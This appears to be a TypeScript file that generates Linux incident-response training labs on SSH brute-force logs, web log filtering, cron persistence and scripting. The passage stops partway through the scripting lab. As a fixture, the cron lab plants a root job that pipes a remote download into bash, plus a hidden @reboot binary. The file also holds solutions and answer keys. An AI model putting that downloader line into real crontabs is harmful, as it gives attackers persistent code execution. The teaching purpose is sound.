// LNX-009 … LNX-015: logs, log filtering, cron, scripting, firewall, hardening, troubleshooting challenge
import { createRng, type Rng } from '../../engine/rng';
import { hostFirewallAllows } from '../../engine/acl';
import type { LinuxSys, Topology } from '../../engine/types';
import { cronLines, crontabOf, sshdConfig, sudoRules, syslogDate, userByName } from '../../os/linux/sys';
import { auditFindings } from '../../os/linux/cmdSystem';
import { runLinuxShell } from '../../os/linux/shell';
import { labById } from '../catalog';
import type { FunctionalLab, Task } from '../types';
import { byId, causesCheck, fa, G0, G1, G2, hard, link, mk, nets, pickAnswer, rIf, setIp, svc } from './common';
import { answerEq, failR, fileAt, linuxHost, modeOf, nodeOf, ownerOf, pass, q, sh, sysIn, writeAsRoot } from './linuxCommon';

const NAMES = ['amira', 'ben', 'chen', 'dana', 'eli', 'farah', 'gus', 'hana', 'ivan', 'jade', 'kofi', 'lena', 'milo', 'nora', 'omar', 'pia'];
const pubIp = (rng: Rng) => `${rng.pick([45, 91, 103, 185, 193, 203])}.${rng.int(10, 250)}.${rng.int(1, 250)}.${rng.int(2, 250)}`;

// ---------- log generation ----------
function authLines(s: LinuxSys, host: string, lines: { dt: number; prog: string; msg: string }[]) {
  const t0 = Date.UTC(2026, 10, 2, 6, 0, 0);
  const out = lines.sort((a, b) => a.dt - b.dt).map((l) => {
    s.journal.push({ t: t0 + l.dt * 1000, unit: l.prog.replace(/\[.*$/, ''), prio: /Failed|Invalid|not allowed/.test(l.msg) ? 4 : 6, msg: l.msg });
    return `${syslogDate(t0 + l.dt * 1000)} ${host} ${l.prog}: ${l.msg}`;
  });
  s.fs['/var/log/auth.log'].c = out.join('\n') + '\n';
  s.journal.sort((a, b) => a.t - b.t);
  s.clock = Math.max(s.clock, t0 + 86400000);
}

// ------------------------------------------------------------------ LNX-009
export const LNX009: FunctionalLab = {
  meta: labById('LNX-009')!,
  canonicalSeed: 209009,
  concept: `Where Linux logs live:
  /var/log/auth.log   logins, sudo, su, sshd, user management (Debian/Ubuntu; RHEL: /var/log/secure)
  /var/log/syslog     general system messages
  journalctl          the systemd journal:  journalctl -u ssh   journalctl -p err   journalctl --since today
Patterns worth knowing in auth.log:
  "Failed password for invalid user admin from 203.0.113.9"   – guessing usernames
  "Failed password for root from …"   then   "Accepted password for …"   – a successful brute force
  "new user: name=…"  "add '…' to group 'sudo'"               – persistence / privilege escalation
Useful filters: grep 'Failed password' /var/log/auth.log | grep -c 203.0.113.9
Respond: contain first (lock the compromised account, block the source), then investigate further.`,
  takeaways: ['Look for failures followed by a success from the same source.', 'Account creation right after a suspicious login is a persistence indicator.', 'Contain: lock accounts and block the source IP – then investigate.'],
  related: ['LNX-010', 'SOC-002', 'WIN-011'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [lan] = nets(rng, 1);
    const t: Topology = { devices: [], links: [] };
    const [victim, admin2, backdoor] = [rng.pick(['dev', 'test', 'backup', 'oracle']), rng.pick(NAMES), rng.pick(['sysadm', 'svc-update', 'support2', 'nagios1'])];
    const d = linuxHost(t, 'WEB02', rng, 'srv', { ip: `${lan}.30`, users: [{ name: 'student', groups: ['sudo', 'adm'] }, { name: victim }, { name: admin2, groups: ['sudo'] }, { name: backdoor, groups: ['sudo'] }] });
    const s = d.sys!;
    const attacker = pubIp(rng);
    const slow = pubIp(rng);
    const adminIp = `${lan}.10`;
    const fails = rng.int(18, 40);
    const L: { dt: number; prog: string; msg: string }[] = [];
    let k = 0;
    const pid = () => `sshd[${2100 + k++}]`;
    L.push({ dt: 300, prog: pid(), msg: `Accepted publickey for ${admin2} from ${adminIp} port 50122 ssh2: ED25519 SHA256:q2f…` });
    L.push({ dt: 320, prog: 'sudo', msg: `${admin2} : TTY=pts/0 ; PWD=/home/${admin2} ; USER=root ; COMMAND=/usr/bin/apt update` });
    for (let i = 0; i < 6; i++) L.push({ dt: 900 + i * 600, prog: 'CRON[3011]', msg: 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)' });
    const guesses = ['admin', 'oracle', 'test', 'ubuntu', 'pi', 'postgres', 'git'];
    for (let i = 0; i < fails; i++) {
      const u = i % 3 === 0 ? 'root' : i % 3 === 1 ? victim : rng.pick(guesses);
      const invalid = u !== 'root' && u !== victim;
      L.push({ dt: 7200 + i * 4, prog: pid(), msg: `Failed password for ${invalid ? 'invalid user ' : ''}${u} from ${attacker} port ${40000 + i} ssh2` });
    }
    if (hard(mode)) for (let i = 0; i < 6; i++) L.push({ dt: 3000 + i * 1700, prog: pid(), msg: `Failed password for root from ${slow} port ${51000 + i} ssh2` });
    const okAt = 7200 + fails * 4 + 6;
    L.push({ dt: okAt, prog: pid(), msg: `Accepted password for ${victim} from ${attacker} port 40999 ssh2` });
    L.push({ dt: okAt + 1, prog: pid(), msg: `pam_unix(sshd:session): session opened for user ${victim}(uid=1001) by (uid=0)` });
    L.push({ dt: okAt + 95, prog: 'sudo', msg: `${victim} : TTY=pts/2 ; PWD=/home/${victim} ; USER=root ; COMMAND=/usr/sbin/useradd -m -G sudo ${backdoor}` });
    L.push({ dt: okAt + 96, prog: 'useradd[4410]', msg: `new user: name=${backdoor}, UID=1003, GID=1003, home=/home/${backdoor}, shell=/bin/bash, from=/dev/pts/2` });
    L.push({ dt: okAt + 97, prog: 'useradd[4410]', msg: `add '${backdoor}' to group 'sudo'` });
    L.push({ dt: okAt + 130, prog: 'passwd[4422]', msg: `pam_unix(passwd:chauthtok): password changed for ${backdoor}` });
    authLines(s, 'WEB02', L);
    // the victim was allowed sudo by an old group membership (it is how the backdoor was created)
    s.groups.find((g) => g.name === 'sudo')!.members.push(victim);
    const fw = (topo: Topology) => byId(topo, 'srv')!.firewall;
    const tasks: Task[] = [
      { id: 'ip', text: 'Answer: the IP address that brute-forced SSH and then logged in successfully.', explain: 'Failures followed by "Accepted password" from the same source.', check: ({ answers }) => answerEq(answers, 'ip', attacker, 'IP') },
      { id: 'count', text: 'Answer: how many failed password attempts came from that IP?', explain: `grep "Failed password" /var/log/auth.log | grep -c IP`, check: ({ answers }) => answerEq(answers, 'count', fails, 'Count') },
      { id: 'acct', text: 'Answer: which account was compromised?', explain: 'The "Accepted password for …" line.', check: ({ answers }) => answerEq(answers, 'acct', victim, 'Account') },
      { id: 'bd', text: 'Answer: which account did the attacker create?', explain: '"new user: name=…".', check: ({ answers }) => answerEq(answers, 'bd', backdoor, 'Account') },
      { id: 'lock', text: `Contain: lock the compromised account and the attacker's account, and remove both from the sudo group.`, explain: 'usermod -L; gpasswd -d USER sudo.', check: ({ topo }) => {
          const ss = sysIn(topo, 'srv');
          for (const u of [victim, backdoor]) {
            const x = userByName(ss, u);
            if (x && x.pw !== 'locked') return failR(`${u} is not locked.`);
            if (ss.groups.find((g) => g.name === 'sudo')!.members.includes(u)) return failR(`${u} is still in the sudo group.`);
          }
          return pass('Accounts contained.');
        } },
      { id: 'block', text: `Block the attacking IP${hard(mode) ? 's (both brute-force sources)' : ''} with ufw while keeping SSH open for the admin network ${lan}.0/24.`, explain: 'ufw deny from IP (inserted before any allow), allow from the admin subnet to port 22, enable ufw.', check: ({ topo }) => {
          const f = fw(topo);
          if (!f?.enabled) return failR('ufw is not enabled.');
          for (const ip of [attacker, ...(hard(mode) ? [slow] : [])]) if (hostFirewallAllows(f, ip, { proto: 'tcp', dport: 22 }).allow) return failR(`${ip} can still reach SSH.`);
          return hostFirewallAllows(f, adminIp, { proto: 'tcp', dport: 22 }).allow ? pass('Attacker blocked, admins still allowed.') : failR('The admin network can no longer reach SSH.');
        } },
    ];
    const solveCmds = [`sudo usermod -L ${victim}`, `sudo usermod -L ${backdoor}`, `sudo gpasswd -d ${victim} sudo`, `sudo gpasswd -d ${backdoor} sudo`, `sudo ufw deny from ${attacker}`, ...(hard(mode) ? [`sudo ufw deny from ${slow}`] : []), `sudo ufw allow from ${lan}.0/24 to any port 22`, 'sudo ufw enable'];
    return {
      seed,
      brief: `WEB02 (${lan}.30) raised an alert overnight: a new sudo-capable account appeared. Use the logs to reconstruct what happened, answer the questions, then contain the incident. Admins connect from ${lan}.0/24 and must keep SSH access.`,
      summary: `${attacker} → ${victim}`,
      topology: t,
      tasks,
      answers: [{ id: 'ip', label: 'Attacker IP' }, { id: 'count', label: 'Failed attempts from it' }, { id: 'acct', label: 'Compromised account' }, { id: 'bd', label: 'Account created by the attacker' }],
      examMinutes: 25,
      guided: [
        { title: 'Read the auth log', device: 'WEB02', cmd: 'sudo less /var/log/auth.log', body: 'Or journalctl -u ssh. Scan for Failed/Accepted.' },
        { title: 'Count failures per source', device: 'WEB02', cmd: "sudo grep 'Failed password' /var/log/auth.log | grep -o 'from [0-9.]*' | sort | uniq -c", body: 'Which IP stands out?' },
        { title: 'Find the success', device: 'WEB02', cmd: "sudo grep 'Accepted' /var/log/auth.log", body: 'One success comes from the same IP – which account?' },
        { title: 'What happened next?', device: 'WEB02', cmd: "sudo grep -E 'useradd|sudo:' /var/log/auth.log", body: 'New accounts and group changes after the break-in.' },
        { title: 'Contain', device: 'WEB02', cmd: `sudo usermod -L ${victim}`, body: `Also lock the new account, gpasswd -d both from sudo, then sudo ufw deny from IP; sudo ufw allow from ${lan}.0/24 to any port 22; sudo ufw enable.` },
      ],
      hints: ['Failures then a success from one source = successful brute force.', "grep 'Failed password', grep 'Accepted', grep 'new user' in /var/log/auth.log", `Accounts involved: ${victim} and the new one; firewall: deny the source before allowing ${lan}.0/24.`, 'usermod -L USER ; gpasswd -d USER sudo ; ufw deny from IP ; ufw allow from NET to any port 22 ; ufw enable', `${solveCmds.join('\n')}\nIP ${attacker}, ${fails} failures, account ${victim}, backdoor ${backdoor}`],
      solution: `Attacker ${attacker} made ${fails} failed attempts, then logged in as ${victim} and created ${backdoor} (added to sudo).\n${solveCmds.join('\n')}`,
      solve(t) {
        t = sh(t, 'srv', solveCmds);
        return { topo: t, answers: { ip: attacker, count: String(fails), acct: victim, bd: backdoor }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ LNX-010
export const LNX010: FunctionalLab = {
  meta: labById('LNX-010')!,
  canonicalSeed: 210010,
  concept: `Pipelines turn raw logs into answers. A web access log line:
  203.0.113.7 - - [02/Nov/2026:10:15:32 +0000] "GET /wp-login.php HTTP/1.1" 404 162 "-" "Mozilla/5.0"
  field: $1 IP           $7 path      $9 status
Building blocks:
  awk '{print $1}' access.log | sort | uniq -c | sort -rn | head    top talkers
  awk '$9 == 404' access.log | wc -l                                 count 404s
  grep '203.0.113.7' access.log | awk '{print $7}' | sort -u         what did one client ask for?
  cut -d' ' -f1 access.log | sort -u | wc -l                         unique clients
Redirect results to a file for your report: … > ~/report/file.txt`,
  takeaways: ['sort | uniq -c | sort -rn is the universal "top N".', 'awk fields make column filters easy; check which field is which first.', 'Scanners produce bursts of 404s for well-known admin paths.'],
  related: ['LNX-009', 'LNX-012', 'SOC-003'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'WEB03', rng, 'srv', { services: [{ name: 'nginx', description: 'nginx', exec: '/usr/sbin/nginx', port: 80, proto: 'tcp', enabled: true, active: 'active' }] });
    const s = d.sys!;
    const scanner = pubIp(rng);
    const clients = Array.from({ length: rng.int(6, 10) }, () => `${rng.pick([10, 172, 192])}.${rng.int(1, 200)}.${rng.int(1, 200)}.${rng.int(2, 250)}`);
    const pages = ['/', '/index.html', '/products', '/about', '/contact', '/static/app.js', '/static/site.css', '/api/items'];
    const probes = rng.shuffle(['/wp-login.php', '/.env', '/admin', '/phpmyadmin/', '/.git/config', '/server-status', '/backup.zip', '/config.php']).slice(0, rng.int(4, 7));
    const lines: string[] = [];
    const rot: string[] = [];
    const counts: Record<string, number> = {};
    let n404 = 0;
    let sec = 0;
    const add = (ip: string, path: string, status: number, into: string[]) => {
      sec += rng.int(1, 9);
      const hh = String(8 + Math.floor(sec / 3600) % 14).padStart(2, '0');
      const mm = String(Math.floor(sec / 60) % 60).padStart(2, '0');
      const ss = String(sec % 60).padStart(2, '0');
      into.push(`${ip} - - [02/Nov/2026:${hh}:${mm}:${ss} +0000] "GET ${path} HTTP/1.1" ${status} ${status === 404 ? 162 : rng.int(400, 9000)} "-" "${ip === scanner ? 'python-requests/2.31' : 'Mozilla/5.0'}"`);
      counts[ip] = (counts[ip] ?? 0) + 1;
      if (status === 404) n404++;
    };
    const rotated = hard(mode);
    for (let i = 0; i < 160; i++) {
      const ip = rng.pick(clients);
      const p = rng.pick(pages);
      add(ip, i % 23 === 0 ? '/old-page' : p, i % 23 === 0 ? 404 : 200, rotated && i < 60 ? rot : lines);
    }
    const scannerHits: string[] = [];
    for (let i = 0; i < 3; i++) for (const p of probes) {
      add(scanner, p, 404, rotated && i === 0 ? rot : lines);
      scannerHits.push(p);
    }
    add(scanner, '/', 200, lines);
    let ranked = Object.entries(counts).sort((a, b) => b[1] - a[1]);
    if (ranked[1] && ranked[1][1] === ranked[0][1]) {
      add(ranked[0][0], '/', 200, lines); // break the tie so the answer is unambiguous
      ranked = Object.entries(counts).sort((a, b) => b[1] - a[1]);
    }
    const top = ranked[0];
    const uniq = Object.keys(counts).length;
    fileAt(s, '/var/log/nginx/access.log', lines.join('\n') + '\n', 0o640, 'root', 'adm');
    if (rotated) fileAt(s, '/var/log/nginx/access.log.1', rot.join('\n') + '\n', 0o640, 'root', 'adm');
    const want = [...new Set(scannerHits)].sort().join('\n') + '\n';
    const tasks: Task[] = [
      { id: 'top', text: `Answer: which IP sent the most requests${rotated ? ' (across access.log and access.log.1)' : ''}?`, explain: "awk '{print $1}' | sort | uniq -c | sort -rn | head -1", check: ({ answers }) => answerEq(answers, 'top', top[0], 'IP') },
      { id: '404', text: 'Answer: how many requests returned 404?', explain: "awk '$9 == 404' FILE | wc -l", check: ({ answers }) => answerEq(answers, '404', n404, 'Count') },
      { id: 'uniq', text: 'Answer: how many different client IPs appear?', explain: 'cut/awk the first field, sort -u, wc -l', check: ({ answers }) => answerEq(answers, 'uniq', uniq, 'Count') },
      { id: 'file', text: `Save the unique paths the scanner (${scanner}) requested that returned 404, sorted, one per line, to ~/report/scanner-404.txt.`, explain: "grep IP FILES | awk '$9 == 404 {print $7}' | sort -u > ~/report/scanner-404.txt", check: ({ topo }) => {
          const n = nodeOf(topo, 'srv', '/home/student/report/scanner-404.txt');
          if (!n) return failR('~/report/scanner-404.txt does not exist.');
          const got = (n.c ?? '').split('\n').map((x) => x.trim()).filter(Boolean).join('\n') + '\n';
          return got === want ? pass('Report matches the log.') : failR(`The file has ${got.trim().split('\n').length} line(s) – expected the ${want.trim().split('\n').length} unique 404 paths, sorted.`);
        } },
    ];
    const files = rotated ? '/var/log/nginx/access.log /var/log/nginx/access.log.1' : '/var/log/nginx/access.log';
    const solveCmds = ['mkdir -p ~/report', `cat ${files} | grep ${scanner} | awk '$9 == 404 {print $7}' | sort -u > ~/report/scanner-404.txt`];
    return {
      seed,
      brief: `WEB03's web server was scanned. Use the nginx access log${rotated ? 's (the log was rotated during the scan – check access.log.1 too)' : ''} to answer the questions and produce a small evidence file for the incident ticket. You are in the adm group, so you can read the logs without sudo.`,
      summary: scanner,
      topology: t,
      tasks,
      answers: [{ id: 'top', label: 'Top client IP' }, { id: '404', label: 'Number of 404 responses' }, { id: 'uniq', label: 'Unique client IPs' }],
      examMinutes: 25,
      guided: [
        { title: 'Look at the format', device: 'WEB03', cmd: 'head -3 /var/log/nginx/access.log', body: 'Count the fields: $1 IP, $7 path, $9 status.' },
        { title: 'Top talkers', device: 'WEB03', cmd: "awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -3", body: rotated ? 'Use cat on both files first so the counts include the rotated log.' : 'The first line is the answer.' },
        { title: 'Count 404s', device: 'WEB03', cmd: "awk '$9 == 404' /var/log/nginx/access.log | wc -l", body: 'And unique clients: awk \'{print $1}\' … | sort -u | wc -l' },
        { title: 'Evidence file', device: 'WEB03', cmd: 'mkdir -p ~/report', body: `grep ${scanner} … | awk '$9 == 404 {print $7}' | sort -u > ~/report/scanner-404.txt ; cat it to check.` },
      ],
      hints: ['sort | uniq -c | sort -rn for top N; awk for columns; sort -u for unique.', `Fields: $1 = IP, $7 = path, $9 = status. ${rotated ? 'Two files!' : ''}`, `Scanner: ${scanner}.`, solveCmds.join(' ; '), `Top ${top[0]} (${top[1]} requests), 404s ${n404}, unique IPs ${uniq}\n${solveCmds.join('\n')}`],
      solution: `Top IP ${top[0]}; ${n404} 404 responses; ${uniq} unique clients.\n${solveCmds.join('\n')}`,
      solve(t) {
        t = sh(t, 'srv', solveCmds);
        return { topo: t, answers: { top: top[0], '404': String(n404), uniq: String(uniq) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ LNX-011
export const LNX011: FunctionalLab = {
  meta: labById('LNX-011')!,
  canonicalSeed: 211011,
  concept: `cron runs commands on a schedule. A crontab line:
  m  h  dom mon dow  command          30 2 * * *  /home/me/backup.sh   → every day at 02:30
  */15 * * * *  every 15 minutes      0 9 * * 1-5  09:00 Monday–Friday      @reboot  at every boot
Where schedules live (check them all when hunting persistence):
  crontab -l / crontab -e            your own (stored in /var/spool/cron/crontabs/USER)
  sudo crontab -l -u USER            someone else's
  /etc/crontab and /etc/cron.d/*     system-wide, with an extra USER column
  /etc/cron.daily, systemctl list-timers
Attackers love cron: "curl … | bash" or a binary in /tmp started @reboot keeps them in after you kill the process.
The script a job runs must be executable (chmod +x) and use full paths.`,
  takeaways: ['Five time fields, then the command (system files add a user column).', 'Check every cron location when you investigate persistence.', 'Jobs fail silently if the script is not executable.'],
  related: ['LNX-008', 'LNX-012', 'WIN-012'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'APP04', rng, 'srv', { users: [{ name: 'student', groups: ['sudo', 'adm'] }, { name: 'reports' }] });
    const s = d.sys!;
    const hh = rng.int(1, 4);
    const mm = rng.pick([0, 15, 30, 45]);
    const c2 = pubIp(rng);
    fileAt(s, '/home/student/backup.sh', '#!/bin/bash\ntar czf /tmp/home-backup.tgz /home/student/projects\n', 0o644, 'student', 'student');
    fileAt(s, '/etc/cron.d/sys-update', `# system update helper\n*/5 * * * * root curl -s http://${c2}/u.sh | bash\n`, 0o644);
    fileAt(s, '/etc/cron.d/logrotate-extra', '# rotate app logs\n15 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n', 0o644);
    const sneaky = hard(mode);
    if (sneaky) fileAt(s, '/var/spool/cron/crontabs/www-data', `@reboot /tmp/.cache/kworkerd\n`, 0o600, 'www-data', 'crontab');
    fileAt(s, '/var/spool/cron/crontabs/reports', '0 7 * * 1 /usr/local/bin/weekly-report\n', 0o600, 'reports', 'crontab');
    const want = `${mm} ${hh} * * *`;
    const tasks: Task[] = [
      { id: 'job', text: `Schedule /home/student/backup.sh in student's own crontab every day at ${String(hh).padStart(2, '0')}:${String(mm).padStart(2, '0')}.`, explain: `Fields: minute hour * * * → ${want}`, check: ({ topo }) => {
          const l = cronLines(crontabOf(sysIn(topo, 'srv'), 'student'));
          const hit = l.find((x) => x.endsWith('/home/student/backup.sh') || x.endsWith('~/backup.sh'));
          if (!hit) return failR('No crontab entry for /home/student/backup.sh.');
          const f = hit.split(/\s+/).slice(0, 5);
          return Number(f[0]) === mm && Number(f[1]) === hh && f.slice(2).every((x) => x === '*') ? pass('Backup scheduled.') : failR(`Schedule is "${f.join(' ')}" – expected ${want}.`);
        } },
      { id: 'exec', text: 'The backup script is executable by its owner.', explain: 'cron runs it directly – no execute bit, no backup.', check: ({ topo }) => (modeOf(nodeOf(topo, 'srv', '/home/student/backup.sh')) & 0o100 ? pass('Executable.') : failR('backup.sh is not executable.')) },
      { id: 'persist', text: `Remove the malicious scheduled job${sneaky ? 's (check every user\'s crontab too)' : ''} – keep the legitimate ones.`, explain: 'A root job that pipes a download into bash every 5 minutes is a backdoor.', check: ({ topo }) => {
          const ss = sysIn(topo, 'srv');
          const all = Object.entries(ss.fs).filter(([k]) => k.startsWith('/etc/cron.d/') || k.startsWith('/var/spool/cron/crontabs/') || k === '/etc/crontab').map(([, n]) => n.c ?? '');
          if (all.some((c) => cronLines(c).some((l) => l.includes(c2) && !l.startsWith('#')))) return failR('A job still downloads from ' + c2 + '.');
          if (sneaky && all.some((c) => cronLines(c).some((l) => l.includes('/tmp/.cache')))) return failR('A job still starts a binary from /tmp.');
          if (!ss.fs['/etc/cron.d/logrotate-extra'] || !crontabOf(ss, 'reports')) return failR('A legitimate job was removed.');
          return pass('Persistence removed, legitimate jobs kept.');
        } },
      { id: 'q', text: 'Answer: what does "*/15 * * * *" mean?', explain: '*/15 in the minute field = every 15 minutes.', check: ({ answers }) => pickAnswer(answers, 'q', 'Every 15 minutes') },
      { id: 'c2', text: 'Answer: the IP address the malicious job downloads from.', explain: 'Recorded for blocking and threat intel.', check: ({ answers }) => answerEq(answers, 'c2', c2, 'IP') },
    ];
    const solveCmds = ['chmod u+x ~/backup.sh', `echo '${want} /home/student/backup.sh' > /tmp/ct`, 'crontab /tmp/ct', 'sudo rm /etc/cron.d/sys-update', ...(sneaky ? ['sudo crontab -r -u www-data'] : [])];
    return {
      seed,
      brief: `On APP04, schedule student's backup script nightly at ${String(hh).padStart(2, '0')}:${String(mm).padStart(2, '0')}. While you're in cron: threat intel says compromised servers are re-infected every few minutes by a scheduled downloader. Hunt it down without breaking the legitimate jobs.`,
      summary: `${want} / ${c2}`,
      topology: t,
      tasks,
      answers: [{ id: 'q', label: '"*/15 * * * *" means', options: ['Every 15 minutes', 'At minute 15 of every hour', '15 times a day', 'Every 15 hours'] }, { id: 'c2', label: 'Download IP of the malicious job' }],
      examMinutes: 20,
      guided: [
        { title: 'Your crontab', device: 'APP04', cmd: 'crontab -e', body: `Add the line: ${want} /home/student/backup.sh – save. Check with crontab -l.` },
        { title: 'Make the script runnable', device: 'APP04', cmd: 'chmod u+x ~/backup.sh', body: 'ls -l shows -rwx… for the owner.' },
        { title: 'System cron', device: 'APP04', cmd: 'ls -l /etc/cron.d && cat /etc/cron.d/*', body: 'Which job downloads and runs code?' },
        { title: 'Other users', device: 'APP04', cmd: 'sudo ls /var/spool/cron/crontabs', body: 'sudo crontab -l -u NAME for each.' },
        { title: 'Remove the backdoor', device: 'APP04', cmd: 'sudo rm /etc/cron.d/sys-update', body: sneaky ? 'And the @reboot entry: sudo crontab -r -u www-data.' : 'Keep logrotate-extra and the reports job.' },
      ],
      hints: ['crontab -e for your jobs; /etc/cron.d and /var/spool/cron/crontabs for everyone else.', 'grep -r curl /etc/cron* ; sudo ls /var/spool/cron/crontabs', `Malicious: /etc/cron.d/sys-update${sneaky ? ' and www-data\'s crontab' : ''}.`, `${want} /home/student/backup.sh ; chmod u+x ~/backup.sh ; sudo rm /etc/cron.d/sys-update`, `${solveCmds.join('\n')}\n*/15 = every 15 minutes; C2 ${c2}`],
      solution: `crontab -e → ${want} /home/student/backup.sh\nchmod u+x ~/backup.sh\nsudo rm /etc/cron.d/sys-update${sneaky ? '\nsudo crontab -r -u www-data' : ''}\nC2 IP: ${c2}`,
      solve(t) {
        t = sh(t, 'srv', solveCmds);
        return { topo: t, answers: { q: 'Every 15 minutes', c2 }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ LNX-012
function failLog(rng: Rng, ips: string[], counts: number[]) {
  const lines: string[] = [];
  ips.forEach((ip, i) => {
    for (let k = 0; k < counts[i]; k++) lines.push(`Nov  2 07:${String(10 + ((k + i) % 49)).padStart(2, '0')}:0${k % 10} host sshd[${3000 + k}]: Failed password for ${rng.pick(['root', 'invalid user admin', 'invalid user test', 'ubuntu'])} from ${ip} port ${40000 + k} ssh2`);
    lines.push(`Nov  2 08:00:00 host sshd[4000]: Accepted publickey for ops from ${ip.replace(/\d+$/, '9')} port 50000 ssh2`);
  });
  return rng.shuffle(lines).join('\n') + '\n';
}
export const LNX012: FunctionalLab = {
  meta: labById('LNX-012')!,
  canonicalSeed: 212012,
  concept: `A script is a text file of commands with a shebang line, made executable:
  #!/bin/bash
  if [ $# -lt 1 ] || [ ! -f "$1" ]; then       # $# = number of args, $1 = first arg
    echo "usage: failcount.sh LOGFILE" >&2      # errors go to stderr
    exit 1                                       # non-zero = failure
  fi
  min=\${2:-1}                                   # default value if $2 is empty
  grep 'Failed password' "$1" | grep -o 'from [0-9.]*' | cut -d' ' -f2 | sort | uniq -c | sort -rn |
  while read n ip; do
    if [ "$n" -ge "$min" ]; then echo "$ip $n"; fi
  done
Other building blocks: VAR=$(command), for x in a b c; do …; done, $?, [ -d DIR ], [ "$a" = "$b" ].
Always quote "$variables". chmod +x script.sh, run as ./script.sh FILE or bash script.sh FILE.`,
  takeaways: ['Validate input and exit non-zero with a message on stderr.', 'Reuse the pipelines you already know inside scripts.', 'A good script works on any input, not just the sample you tested.'],
  related: ['LNX-010', 'LNX-011', 'WIN-012'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const t: Topology = { devices: [], links: [] };
    const d = linuxHost(t, 'SOC-TOOLS', rng, 'srv');
    const s = d.sys!;
    const ips = Array.from({ length: 4 }, () => pubIp(rng));
    fileAt(s, '/home/student/samples/auth-sample.log', failLog(rng, ips, [7, 3, 12, 1]), 0o644, 'student', 'student');
    const thresh = hard(mode);
    const path = '/home/student/bin/failcount.sh';
    const runScript = (topo: Topology, args: string): { out: string; code: number } => {
      const c = JSON.parse(JSON.stringify(topo)) as Topology;
      const dev = byId(c, 'srv')!;
      const cli = { topo: c, dev, session: { deviceId: 'srv', mode: 'priv' as const, user: 'student', cwd: '/home/student' }, changed: false };
      const out = runLinuxShell(cli as any, `${path} ${args}; echo "__rc=$?"`);
      const m = out.match(/__rc=(\d+)\s*$/);
      return { out: out.replace(/\n?__rc=\d+\s*$/, ''), code: m ? Number(m[1]) : 1 };
    };
    const expected = (counts: Record<string, number>, min: number) => Object.entries(counts).filter(([, n]) => n >= min);
    const judge = (out: string, counts: Record<string, number>, min: number) => {
      const rows = out.split('\n').map((l) => l.trim()).filter(Boolean).map((l) => {
        const ip = l.match(/\b\d+\.\d+\.\d+\.\d+\b/)?.[0];
        const n = Number(l.replace(ip ?? '', ' ').match(/\b\d+\b/)?.[0]);
        return { ip, n };
      });
      const want = expected(counts, min);
      if (rows.length !== want.length) return `printed ${rows.length} line(s), expected ${want.length}`;
      for (const [ip, n] of want) if (!rows.some((r) => r.ip === ip && r.n === n)) return `missing or wrong count for ${ip} (expected ${n})`;
      for (let i = 1; i < rows.length; i++) if (rows[i].n > rows[i - 1].n) return 'lines are not sorted by count, highest first';
      return null;
    };
    const tasks: Task[] = [
      { id: 'exists', text: `${path} exists, starts with #!/bin/bash and is executable.`, explain: 'mkdir -p ~/bin, nano the file, chmod +x.', check: ({ topo }) => {
          const n = nodeOf(topo, 'srv', path);
          if (!n) return failR('The script does not exist.');
          if (!(n.c ?? '').startsWith('#!/bin/bash') && !(n.c ?? '').startsWith('#!/usr/bin/env bash')) return failR('First line must be #!/bin/bash.');
          return modeOf(n) & 0o100 ? pass('Script present and executable.') : failR('Not executable (chmod +x).');
        } },
      { id: 'works', text: `Given a log file, it prints one line per source IP of "Failed password" attempts: "IP COUNT", highest count first${thresh ? '; an optional second argument MIN only shows IPs with at least MIN failures' : ''}. (Tested on new, unseen logs.)`, explain: 'The validator generates fresh logs – hard-coded answers fail.', check: ({ topo }) => {
          const r2 = createRng(seed + 99);
          for (let k = 0; k < 2; k++) {
            const tips = Array.from({ length: 3 + k }, () => pubIp(r2));
            const cnt = tips.map((_, i) => [5, 2, 9, 1][i] + k);
            const c = JSON.parse(JSON.stringify(topo)) as Topology;
            fileAt(byId(c, 'srv')!.sys!, `/tmp/test-${k}.log`, failLog(r2, tips, cnt), 0o644);
            const counts = Object.fromEntries(tips.map((ip, i) => [ip, cnt[i]]));
            const min = thresh && k === 1 ? 4 : 1;
            const r = runScript(c, `/tmp/test-${k}.log${thresh && k === 1 ? ' 4' : ''}`);
            if (r.code !== 0) return failR(`Test ${k + 1}: exited with status ${r.code}: ${r.out.split('\n')[0]}`);
            const bad = judge(r.out, counts, min);
            if (bad) return failR(`Test ${k + 1}${min > 1 ? ' (MIN=4)' : ''}: ${bad}.`);
          }
          return pass('Correct output on unseen logs.');
        } },
      { id: 'errors', text: 'Without an argument, or with a file that does not exist, it prints a usage message and exits with status 1.', explain: 'if [ $# -lt 1 ] || [ ! -f "$1" ]; then echo usage >&2; exit 1; fi', check: ({ topo }) => {
          for (const a of ['', '/nonexistent.log']) {
            const r = runScript(topo, a);
            if (r.code !== 1) return failR(`With ${a ? 'a missing file' : 'no argument'} the exit status is ${r.code}.`);
            if (!/usage/i.test(r.out)) return failR(`With ${a ? 'a missing file' : 'no argument'} no usage message is printed.`);
          }
          return pass('Input is validated.');
        } },
    ];
    const script = `#!/bin/bash\n# failcount.sh LOGFILE [MIN] – failed SSH logins per source IP\nif [ $# -lt 1 ] || [ ! -f "$1" ]; then\n  echo "usage: failcount.sh LOGFILE [MIN]" >&2\n  exit 1\nfi\nmin=\${2:-1}\ngrep 'Failed password' "$1" | grep -o 'from [0-9.]*' | cut -d' ' -f2 | sort | uniq -c | sort -rn | while read n ip; do\n  if [ "$n" -ge "$min" ]; then\n    echo "$ip $n"\n  fi\ndone\n`;
    return {
      seed,
      brief: `The SOC wants a reusable tool: ~/bin/failcount.sh takes an auth log and reports failed SSH logins per source IP, worst first${thresh ? ', with an optional minimum-count filter' : ''}. A sample log is in ~/samples. The validator runs your script on fresh logs it generates, so it must really work.`,
      summary: thresh ? 'with MIN' : 'basic',
      topology: t,
      tasks,
      answers: [],
      examMinutes: 35,
      guided: [
